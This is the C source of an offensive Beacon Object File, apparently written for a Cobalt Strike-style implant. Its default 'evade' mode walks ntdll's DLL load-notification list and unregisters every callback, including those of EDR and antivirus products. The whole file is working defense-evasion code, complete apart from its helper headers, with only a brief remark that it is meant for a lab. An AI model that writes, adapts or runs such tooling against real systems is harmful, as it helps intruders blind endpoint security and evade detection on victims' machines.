/*
 * bof-image-loadnotif-evade [evade|status]
 *
 * Enumerate (and optionally remove) callbacks registered through
 * ntdll!LdrRegisterDllNotification.  EDR/AV userland components often use
 * these callbacks to inspect every DLL loaded into the process.
 *
 * Technique: register a dummy notification callback to obtain a cookie,
 * which is a pointer to an LDR_DLL_NOTIFICATION_ENTRY.  Follow the circular
 * doubly-linked list to the list head stored in ntdll's data section, then
 * walk every entry.  Each entry is:
 *
 *   +0x00 LIST_ENTRY Links (Flink, Blink)
 *   +0x10           NotificationFunction
 *   +0x18           Context
 *
 * `status` lists all registered callbacks and unregisters only the BOF's
 * dummy callback.  `evade` (default) unregisters every notification entry
 * using LdrUnregisterDllNotification, including the dummy, so no registered
 * callback observes subsequent DLL loads in this process.  Removed callbacks
 * are not restored; this lasts for the life of the process and may affect
 * components that rely on load notifications.  List mutation is not
 * serialized against concurrent loader activity; use in a lab/disposable
 * process.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

typedef struct _BOF_LDR_DLL_NOTIF_ENTRY {
    LIST_ENTRY Links;
    PVOID      NotificationFunction;
    PVOID      Context;
} BOF_LDR_DLL_NOTIF_ENTRY;

typedef NTSTATUS (NTAPI *PFN_LdrRegisterDllNotification)(ULONG, PVOID, PVOID,
                                                          PVOID *);
typedef NTSTATUS (NTAPI *PFN_LdrUnregisterDllNotification)(PVOID);

static volatile LONG g_dummy_marker = 0;

static VOID CALLBACK dummy_notification(ULONG reason, PVOID data,
                                        PVOID context)
{
    (void)reason; (void)data; (void)context;
}

static int in_module(ULONG_PTR base, DWORD size, const void *p)
{
    ULONG_PTR a = (ULONG_PTR)p;
    if (!base || !size || !p) return 0;
    if (a < base) return 0;
    return a - base < size;
}

static void module_for_addr(void *addr, char *path, int cap,
                            ULONG_PTR *base_out, DWORD *off_out)
{
    HMODULE hm = NULL;
    MODULEINFO mi;

    if (path && cap > 0) bof_strncpy(path, "<unknown/private>", cap - 1);
    if (base_out) *base_out = 0;
    if (off_out) *off_out = 0;
    if (!addr) return;
    if (!KERNEL32$GetModuleHandleExA(
            GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
            GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
            (LPCSTR)addr, &hm) || !hm) {
        return;
    }
    if (path && cap > 0) {
        DWORD n = KERNEL32$GetModuleFileNameA(hm, path, (DWORD)cap);
        if (n == 0 || n >= (DWORD)cap) bof_strncpy(path, "<module>", cap - 1);
        path[cap - 1] = 0;
    }
    bof_memzero(&mi, sizeof(mi));
    if (PSAPI$GetModuleInformation(KERNEL32$GetCurrentProcess(), hm, &mi,
                                   sizeof(mi))) {
        if (base_out) *base_out = (ULONG_PTR)mi.lpBaseOfDll;
        if (off_out) *off_out = (DWORD)((ULONG_PTR)addr -
                                        (ULONG_PTR)mi.lpBaseOfDll);
    }
}

void go(char *args, int alen)
{
    datap parser;
    char *action = (char *)"evade";
    int alen2 = 0;
    int do_evade = 1;
    HMODULE ntdll;
    MODULEINFO nmi;
    PFN_LdrRegisterDllNotification reg;
    PFN_LdrUnregisterDllNotification unreg;
    PVOID cookie = NULL;
    NTSTATUS st;
    BOF_LDR_DLL_NOTIF_ENTRY *cookie_entry, *head = NULL;
    BOF_LDR_DLL_NOTIF_ENTRY *entries[256];
    int nentries = 0;
    int dummy_seen = 0, unregistered = 0, unreg_failed = 0;
    int i;

    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        action = BeaconDataExtract(&parser, &alen2);
    }
    if (!action || !action[0]) action = (char *)"evade";
    if (bof_stricmp(action, "status") == 0) {
        do_evade = 0;
    } else if (bof_stricmp(action, "evade") == 0) {
        do_evade = 1;
    } else {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: image-loadnotif-evade [evade|status]\n");
        return;
    }

    ntdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        bof_error_win32("GetModuleHandle(ntdll.dll)", KERNEL32$GetLastError(),
                        "ntdll is not loaded");
        return;
    }
    reg = (PFN_LdrRegisterDllNotification)(void *)
        KERNEL32$GetProcAddress(ntdll, "LdrRegisterDllNotification");
    unreg = (PFN_LdrUnregisterDllNotification)(void *)
        KERNEL32$GetProcAddress(ntdll, "LdrUnregisterDllNotification");
    if (!reg || !unreg) {
        bof_error_text("LdrRegisterDllNotification",
                       "notification exports not available on this OS");
        return;
    }
    bof_memzero(&nmi, sizeof(nmi));
    if (!PSAPI$GetModuleInformation(KERNEL32$GetCurrentProcess(), ntdll,
                                    &nmi, sizeof(nmi))) {
        bof_error_win32("GetModuleInformation(ntdll.dll)",
                        KERNEL32$GetLastError(),
                        "cannot determine the ntdll image range");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ DLL load-notification callbacks ================\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] ntdll @ %p (0x%lx bytes); LdrRegisterDllNotification=%p "
                 "LdrUnregisterDllNotification=%p\n",
                 nmi.lpBaseOfDll, (unsigned long)nmi.SizeOfImage,
                 (void *)reg, (void *)unreg);

    st = reg(0, (PVOID)dummy_notification, (PVOID)&g_dummy_marker, &cookie);
    if (st < 0 || !cookie || !bof_mem_readable(cookie)) {
        bof_error_ntstatus("LdrRegisterDllNotification(dummy)", st,
                           "cannot register the probe notification callback");
        return;
    }
    cookie_entry = (BOF_LDR_DLL_NOTIF_ENTRY *)cookie;

    /* Walk links from our entry until the list head inside ntdll. */
    {
        BOF_LDR_DLL_NOTIF_ENTRY *cur = cookie_entry;
        int guard;
        for (guard = 0; guard < 4096; guard++) {
            BOF_LDR_DLL_NOTIF_ENTRY *next;
            if (!bof_mem_readable(cur)) break;
            next = (BOF_LDR_DLL_NOTIF_ENTRY *)cur->Links.Flink;
            if (!next || next == cookie_entry) break;
            if (in_module((ULONG_PTR)nmi.lpBaseOfDll, nmi.SizeOfImage,
                          next)) {
                head = next;
                break;
            }
            if (!bof_mem_readable(next)) break;
            cur = next;
        }
    }
    if (!head) {
        bof_error_text("notification list",
                       "could not locate the ntdll list head from the cookie");
        (void)unreg(cookie);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] list head (ntdll sentinel): %p; probe entry: %p\n",
                 (void *)head, cookie);

    /* Collect entries from head->Flink until head. */
    {
        BOF_LDR_DLL_NOTIF_ENTRY *cur = (BOF_LDR_DLL_NOTIF_ENTRY *)
            head->Links.Flink;
        int guard = 0;

        while (cur && cur != head && guard++ < 4096) {
            if (!bof_mem_readable(cur)) {
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[!] unreadable list entry %p; stopping walk\n",
                             (void *)cur);
                break;
            }
            if (in_module((ULONG_PTR)nmi.lpBaseOfDll, nmi.SizeOfImage, cur)) {
                /* Should not happen: sentinel skipped by cur != head check. */
                cur = (BOF_LDR_DLL_NOTIF_ENTRY *)cur->Links.Flink;
                continue;
            }
            if (nentries < (int)(sizeof(entries) / sizeof(entries[0])))
                entries[nentries++] = cur;
            cur = (BOF_LDR_DLL_NOTIF_ENTRY *)cur->Links.Flink;
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] %d registered DLL notification callback(s):\n", nentries);
    for (i = 0; i < nentries; i++) {
        BOF_LDR_DLL_NOTIF_ENTRY *e = entries[i];
        char mod[256];
        ULONG_PTR mbase = 0;
        DWORD moff = 0;
        int is_dummy = (e == cookie_entry ||
                        e->NotificationFunction == (PVOID)dummy_notification);
        if (is_dummy) dummy_seen = 1;
        bof_memzero(mod, sizeof(mod));
        module_for_addr(e->NotificationFunction, mod, sizeof(mod),
                        &mbase, &moff);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "  [%d] entry=%p callback=%p context=%p%s\n",
                     i + 1, (void *)e, e->NotificationFunction,
                     e->Context, is_dummy ? "  [dummy/BOF]" : "");
        if (mbase)
            BeaconPrintf(CALLBACK_OUTPUT,
                         "      module: %s+0x%lx\n", mod,
                         (unsigned long)moff);
        else
            BeaconPrintf(CALLBACK_OUTPUT,
                         "      module: %s\n", mod);
    }
    if (nentries == 0)
        BeaconPrintf(CALLBACK_OUTPUT, "      (list appears empty)\n");

    if (!do_evade) {
        st = unreg(cookie);
        if (st < 0)
            bof_error_ntstatus("LdrUnregisterDllNotification(dummy)", st,
                               "could not remove the probe callback");
        else
            BeaconPrintf(CALLBACK_OUTPUT,
                         "\n[*] status only: probe callback removed; %d "
                         "registered callback(s) left in place\n",
                         dummy_seen ? nentries - 1 : nentries);
        return;
    }

    for (i = 0; i < nentries; i++) {
        NTSTATUS ur = unreg((PVOID)entries[i]);
        if (ur >= 0) {
            unregistered++;
        } else {
            unreg_failed++;
            bof_error_ntstatus("LdrUnregisterDllNotification", ur,
                               "failed to remove a notification callback");
            bof_error_num("entry", (unsigned long long)(ULONG_PTR)entries[i]);
        }
    }
    if (!dummy_seen) {
        st = unreg(cookie);
        if (st >= 0) unregistered++;
        else unreg_failed++;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[+] unregistered %d notification callback(s), %d failed\n",
                 unregistered, unreg_failed);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] future DLL loads in this process no longer invoke the "
                 "removed callbacks\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[!] removal is in-memory and one-way for this process; "
                 "EDR may re-register or react\n");
}
